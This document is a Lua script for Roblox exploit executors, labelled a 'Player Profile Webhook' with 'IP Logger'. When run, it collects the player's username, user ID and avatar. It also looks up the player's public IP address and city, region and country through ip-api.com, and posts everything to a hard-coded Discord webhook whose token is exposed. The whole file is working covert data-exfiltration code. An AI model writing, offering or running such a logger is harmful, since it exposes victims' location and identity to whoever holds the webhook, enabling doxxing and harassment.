-- Roblox Player Profile Webhook - Premium Look + IP Logger

local WEBHOOK_URL = "https://discord.com/api/webhooks/1497645570578186480/uvca6to6HN7ijYgz2zDgblT3abR78268jHBG79-Rlu6Cm4BYLl-MZtU4zsDv-f82BKx3"

local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")

local player = Players.LocalPlayer

local function GetAvatarUrl(userId, isFullBody)
    local success, response = pcall(function()
        local url
        if isFullBody then
            url = "https://thumbnails.roblox.com/v1/users/avatar?userIds=" .. userId .. "&size=420x420&format=Png"
        else
            url = "https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=" .. userId .. "&size=420x420&format=Png&isCircular=false"
        end
        local json = HttpService:GetAsync(url)
        local data = HttpService:JSONDecode(json)
        return data.data[1].imageUrl
    end)
    
    if success and response then
        return response
    else
        return "https://www.roblox.com/headshot-thumbnail/image?userId=" .. userId .. "&width=420&height=420&format=png"
    end
end

local function GetIPInfo()
    local success, response = pcall(function()
        local ipRequest = request or syn.request or http_request
        local result = ipRequest({
            Url = "http://ip-api.com/json",
            Method = "GET"
        })
        return HttpService:JSONDecode(result.Body)
    end)
    
    if success and response and response.query then
        return response
    else
        return nil
    end
end

local function SendPlayerProfile()
    local username = player.Name
    local displayName = player.DisplayName or username
    local userId = player.UserId
    
    local headshotUrl = GetAvatarUrl(userId, false)
    local fullBodyUrl  = GetAvatarUrl(userId, true)
    local profileUrl = "https://www.roblox.com/users/" .. userId .. "/profile"
    
    local ipInfo = GetIPInfo()
    
    local ipField = "**IP:** `Unknown`"
    local locationField = ""
    
    if ipInfo then
        ipField = "**IP:** `" .. (ipInfo.query or "Unknown") .. "`"
        locationField = "**Location:** " .. (ipInfo.city or "?") .. ", " .. (ipInfo.regionName or "?") .. " (" .. (ipInfo.country or "?") .. ")"
    end
    
    local embed = {
        ["title"] = "👤 " .. displayName .. " (" .. username .. ")",
        ["url"] = profileUrl,
        ["description"] = "Player profile + connection info:",
        ["color"] = 0x00ff88,
        ["thumbnail"] = {
            ["url"] = headshotUrl
        },
        ["image"] = {
            ["url"] = fullBodyUrl
        },
        ["fields"] = {
            {
                ["name"] = "👤 Username",
                ["value"] = "`" .. username .. "`",
                ["inline"] = true
            },
            {
                ["name"] = "🆔 User ID",
                ["value"] = "`" .. userId .. "`",
                ["inline"] = true
            },
            {
                ["name"] = "🌐 IP Address",
                ["value"] = ipField,
                ["inline"] = false
            },
            {
                ["name"] = "📍 Location",
                ["value"] = locationField ~= "" and locationField or "`Unable to fetch`",
                ["inline"] = false
            },
            {
                ["name"] = "🔗 Roblox Profile",
                ["value"] = "[Open Profile](" .. profileUrl .. ")",
                ["inline"] = false
            }
        },
        ["timestamp"] = DateTime.now():ToIsoDate(),
        ["footer"] = {
            ["text"] = "Roblox Player Profile"
        }
    }
    
    local data = {
        ["embeds"] = { embed },
        ["username"] = "Roblox Logger",
        ["avatar_url"] = "https://www.roblox.com/headshot-thumbnail/image?userId=1&width=150&height=150&format=png"
    }
    
    local body = HttpService:JSONEncode(data)
    
    local success, err = pcall(function()
        request({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = body
        })
    end)
    
    if success then
        print("✅ Premium profile with IP sent successfully!")
    else
        print("❌ Failed to send: " .. tostring(err))
    end
end

-- Run the script
SendPlayerProfile()

print("Script loaded - Sending enhanced profile with IP info...")
